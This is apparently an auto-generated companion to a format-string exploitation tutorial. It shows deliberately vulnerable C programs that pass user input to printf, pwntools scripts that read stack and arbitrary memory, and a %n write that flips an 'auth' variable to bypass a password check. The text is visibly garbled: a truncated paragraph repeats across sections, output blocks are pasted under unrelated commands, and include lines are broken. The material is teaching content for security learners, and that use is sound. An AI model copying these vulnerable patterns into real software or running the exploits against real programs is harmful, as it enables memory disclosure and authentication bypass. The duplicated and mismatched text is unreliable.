# Format String Bug

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CD0AA8825749EF8B`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/stack/format-string.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/format-string.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

In C, certain functions can take "format specifier" within strings. Let's look at an example: This prints out: So, it replaced %d with the value, %f with the float value and %x with the hex representation. This is a nice way in C of formatting strings \(string concatenation is quite complicated in C\). Let's try print out the same value in hex 3 times: As expected, we get What happens, however, if we _don't have enough arguments for all the format specifiers_? Erm... what happened here? The key here is that printf expects as many parameters as format string specifiers, and in 32-bit it grabs these parameters from the stack. If there aren't enough parameters on the stack, it'll just _grab the

## Concept

In C, certain functions can take "format specifier" within strings. Let's look at an example: This prints out: So, it replaced %d with the value, %f with the float value and %x with the hex representation. This is a nice way in C of formatting strings \(string concatenation is quite complicated in C\). Let's try print out the same value in hex 3 times: As expected, we get What happens, however, if we _don't have enough arguments for all the format specifiers_? Erm... what happened here? The key here is that printf expects as many parameters as format string specifiers, and in 32-bit it grabs these parameters from the stack. If there aren't enough parameters on the stack, it'll just _grab the

## Objective

Reproduce the documented solution for Format String Bug and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Why it exists
- Why it exists (command 2)
- Why it exists (command 3)
- How to abuse this

## Tools

python, pwntools, strings, file

## Phases

### analysis: Why it exists

In C, certain functions can take "format specifier" within strings. Let's look at an example: This prints out: So, it replaced %d with the value, %f with the float value and %x with the hex representation. This is a nice way in C of formatting strings \(string concatenation is quite complicated in C\). Let's try print out the same value in hex 3 times: As expected, we get What happens, however, if we _don't have enough arguments for all the format specifiers_? Erm... what happened here? The key

```c
int value = 1205;

printf("Decimal: %d\nFloat: %f\nHex: 0x%x", value, (double) value, value);
```

**Expected:** Decimal: 1205
Float: 1205.000000
Hex: 0x4b5
...
4b5 4b5 4b5
...
4b5 5659b000 565981b0

### analysis: Why it exists (command 2)

In C, certain functions can take "format specifier" within strings. Let's look at an example: This prints out: So, it replaced %d with the value, %f with the float value and %x with the hex representation. This is a nice way in C of formatting strings \(string concatenation is quite complicated in C\). Let's try print out the same value in hex 3 times: As expected, we get What happens, however, if we _don't have enough arguments for all the format specifiers_? Erm... what happened here? The key

```c
int value = 1205;

printf("%x %x %x", value, value, value);
```

**Expected:** Decimal: 1205
Float: 1205.000000
Hex: 0x4b5
...
4b5 4b5 4b5
...
4b5 5659b000 565981b0

### analysis: Why it exists (command 3)

In C, certain functions can take "format specifier" within strings. Let's look at an example: This prints out: So, it replaced %d with the value, %f with the float value and %x with the hex representation. This is a nice way in C of formatting strings \(string concatenation is quite complicated in C\). Let's try print out the same value in hex 3 times: As expected, we get What happens, however, if we _don't have enough arguments for all the format specifiers_? Erm... what happened here? The key

```c
int value = 1205;

printf("%x %x %x", value);
```

**Expected:** Decimal: 1205
Float: 1205.000000
Hex: 0x4b5
...
4b5 4b5 4b5
...
4b5 5659b000 565981b0

### analysis: How to abuse this

Surely if it's a bug in the code, the attacker can't do much, right? Well the real issue is when C code takes user-provided input and prints it out using printf. {% file src="../../.gitbook/assets/fmtstr\_arb\_read.zip" caption="Format String" %} If we run this normally, it works at expected: But what happens if we input format string specifieres, such as %x? It reads values off the stack and returns them as the developer wasn't expecting so many format string specifiers.

```c
#include 

int main(void) {
    char buffer[30];
    
    gets(buffer);

    printf(buffer);
    return 0;
}
```

**Expected:** $ ./test 

yes
yes
...
$ ./test

%x %x %x %x %x
f7f74080 0 5657b1c0 782573fc 20782520

### analysis: Choosing Offsets

To print the same value 3 times, using Gets tedious - so, there is a better way in C. The 1$ between tells printf to use the first parameter. However, this also means that attackers can read values an arbitrary offset from the top of the stack - say we know there is a canary at the 6th %p - instead of sending %p %p %p %p %p %p we can just do %6$p. This allows us to be much more efficient.

```c
printf("%x %x %x", value, value, value);
```

### analysis: Choosing Offsets (command 2)

To print the same value 3 times, using Gets tedious - so, there is a better way in C. The 1$ between tells printf to use the first parameter. However, this also means that attackers can read values an arbitrary offset from the top of the stack - say we know there is a canary at the 6th %p - instead of sending %p %p %p %p %p %p we can just do %6$p. This allows us to be much more efficient.

```c
printf("%1$x %1$x %1$x", value);
```

### analysis: Arbitrary Reads

In C, when you want to use a string you use a pointer to the start of the string - this is essentially a value that represents a memory address. So when you use the %s format specifier, it's the _pointer_ that gets passed to it. That means instead of reading a value of the stack, you read _the value in the memory address it points at_. Now this is all very _interesting_ - if you can find a value on the stack that happens to correspond to where you want to read, that is. But what if we could spec

```python
from pwn import *

p = process('./vuln')

payload = p32(0x41424344)
payload += b'|%6$p'

p.sendline(payload)
log.info(p.clean())
```

**Expected:** $ ./test

%x %x %x %x %x %x
f7f74080 0 5657b1c0 782573fc 20782520 25207825
...
$ ./vuln 

ABCD|%6$p
ABCD|0x44434241
...
$ python3 exploit.py

[+] Starting local process './vuln': pid 3204
[*] b'DCBA|0x41424344'
...
$ python3 exploit.py

[+] Starting local process './vuln': pid 3255
[*] b'0x8048000||||'
...
$ python3 exploit.py

[+] Starting local process './vuln': pid 3326
[*] b'\x7fELF\x01\x01\x01||||'

### analysis: Arbitrary Reads (command 2)

In C, when you want to use a string you use a pointer to the start of the string - this is essentially a value that represents a memory address. So when you use the %s format specifier, it's the _pointer_ that gets passed to it. That means instead of reading a value of the stack, you read _the value in the memory address it points at_. Now this is all very _interesting_ - if you can find a value on the stack that happens to correspond to where you want to read, that is. But what if we could spec

```python
from pwn import *

p = process('./vuln')

payload = p32(0x8048000)
payload += b'|%6$s'

p.sendline(payload)
log.info(p.clean())
```

**Expected:** $ ./test

%x %x %x %x %x %x
f7f74080 0 5657b1c0 782573fc 20782520 25207825
...
$ ./vuln 

ABCD|%6$p
ABCD|0x44434241
...
$ python3 exploit.py

[+] Starting local process './vuln': pid 3204
[*] b'DCBA|0x41424344'
...
$ python3 exploit.py

[+] Starting local process './vuln': pid 3255
[*] b'0x8048000||||'
...
$ python3 exploit.py

[+] Starting local process './vuln': pid 3326
[*] b'\x7fELF\x01\x01\x01||||'

### analysis: Arbitrary Reads (command 3)

In C, when you want to use a string you use a pointer to the start of the string - this is essentially a value that represents a memory address. So when you use the %s format specifier, it's the _pointer_ that gets passed to it. That means instead of reading a value of the stack, you read _the value in the memory address it points at_. Now this is all very _interesting_ - if you can find a value on the stack that happens to correspond to where you want to read, that is. But what if we could spec

```python
from pwn import *

p = process('./vuln')

payload = b'%8$p||||'
payload += p32(0x8048000)

p.sendline(payload)
log.info(p.clean())
```

**Expected:** $ ./test

%x %x %x %x %x %x
f7f74080 0 5657b1c0 782573fc 20782520 25207825
...
$ ./vuln 

ABCD|%6$p
ABCD|0x44434241
...
$ python3 exploit.py

[+] Starting local process './vuln': pid 3204
[*] b'DCBA|0x41424344'
...
$ python3 exploit.py

[+] Starting local process './vuln': pid 3255
[*] b'0x8048000||||'
...
$ python3 exploit.py

[+] Starting local process './vuln': pid 3326
[*] b'\x7fELF\x01\x01\x01||||'

### analysis: Arbitrary Writes

Luckily C contains a rarely-used format specifier %n. This specifier takes in a pointer \(memory address\) and writes there the _number of characters written so far_. If we can control the input, we can control how many characters are written an also where we write them. Obviously, there is a _small_ flaw - to write, say, 0x8048000 to a memory address, we would have to write that many characters - and generally buffers aren't quite that big. Luckily there are other format string specifiers for t

```c
#include 

int auth = 0;

int main() {
    char password[100];

    puts("Password: ");
    fgets(password, sizeof password, stdin);
    
    printf(password);
    printf("Auth is %i\n", auth);

    if(auth == 10) {
        puts("Authenticated!");
    }
}
```

### analysis: Work out the location of auth

As it's a global variable, it's within the binary itself. We can check the location using readelf to check for symbols. Location of auth is 0x0804c028.

**Expected:** $ readelf -s auth | grep auth
    34: 00000000     0 FILE    LOCAL  DEFAULT  ABS auth.c
    57: 0804c028     4 OBJECT  GLOBAL DEFAULT   24 auth

### exploitation: Writing the Exploit

We're lucky there's no null bytes, so there's no need to change the order. Buffer is the 7th %p. And easy peasy:

```python
from pwn import *

AUTH = 0x804c028

p = process('./auth')

payload = p32(AUTH)
payload += b'|' * 6         # We need to write the value 10, AUTH is 4 bytes, so we need 6 more for %n
payload += b'%7$n'

print(p.clean().decode('latin-1'))
p.sendline(payload)
print(p.clean().decode('latin-1'))
```

**Expected:** $ ./auth 

Password: 
%p %p %p %p %p %p %p %p %p
0x64 0xf7f9f580 0x8049199 (nil) 0x1 0xf7ff5980 0x25207025 0x70252070 0x20702520
...
[+] Starting local process './auth': pid 4045
Password: 

[*] Process './auth' stopped with exit code 0 (pid 4045)
(À\x04||||||
Auth is 10
Authenticated!

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/stack/format-string.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/format-string.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
